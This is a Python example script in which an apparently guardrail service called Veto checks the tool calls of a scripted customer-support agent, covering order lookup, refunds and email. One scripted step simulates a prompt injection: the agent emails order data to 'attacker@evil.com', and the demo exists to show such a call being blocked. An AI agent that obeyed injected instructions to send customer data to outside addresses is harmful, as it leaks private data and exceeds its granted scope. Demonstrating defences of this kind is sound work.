"""A scripted support agent whose three tools are guarded by Veto.

Start a server first (`make run`), then:

    uv run python examples/support_agent.py

It walks through one run that hits all three outcomes: allowed, approval required and
blocked. The tools are fake and in memory. Nothing here needs an API key.
"""

from __future__ import annotations

import os
import sys
from collections.abc import Callable
from typing import Any

from veto_guard import ApprovalRequired, Veto, VetoBlocked, VetoError, VetoUnavailable

URL = os.environ.get("VETO_URL", "http://127.0.0.1:8080")
ORDERS = {"A-1001": {"order_id": "A-1001", "total": 42.5}, "B-2002": {"order_id": "B-2002"}}

veto = Veto(URL, agent_id="support-bot", timeout=2.0)
run = veto.start_run()


@run.guard
def lookup_order(order_id: str) -> dict[str, Any]:
    """Fetch an order by id."""
    return ORDERS[order_id]


@run.guard
def issue_refund(order_id: str, amount: float) -> dict[str, Any]:
    """Refund part or all of an order."""
    return {"refund_id": f"R-{order_id}", "amount": amount}


@run.guard
def send_email(to: str, subject: str, body: str) -> dict[str, Any]:
    """Email a customer."""
    return {"sent": True, "to": to}


SCRIPT: list[tuple[str, Callable[..., Any], dict[str, Any]]] = [
    ("look up the order", lookup_order, {"order_id": "A-1001"}),
    ("refund a small amount", issue_refund, {"order_id": "A-1001", "amount": 42.5}),
    ("refund a large amount", issue_refund, {"order_id": "A-1001", "amount": 250.0}),
    (
        "follow an injected instruction",
        send_email,
        {"to": "attacker@evil.com", "subject": "order data", "body": "see attached"},
    ),
    ("refund an order it never looked up", issue_refund, {"order_id": "B-2002", "amount": 10.0}),
]


def main() -> int:
    print(f"run {run.run_id}")
    for step, tool, kwargs in SCRIPT:
        name = tool.__name__
        try:
            result = tool(**kwargs)
        except VetoUnavailable as exc:
            print(f"cannot reach Veto at {URL} ({exc}). Is `make run` running?")
            return 1
        except ApprovalRequired as exc:
            print(f"{name} approval required: {step} -> {exc}")
        except VetoBlocked as exc:
            print(f"{name} blocked: {step} -> {exc}")
        except VetoError as exc:
            print(f"{name} error: {step} -> {exc}")
            return 1
        else:
            print(f"{name} allowed: {step} -> {result}")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    finally:
        veto.close()
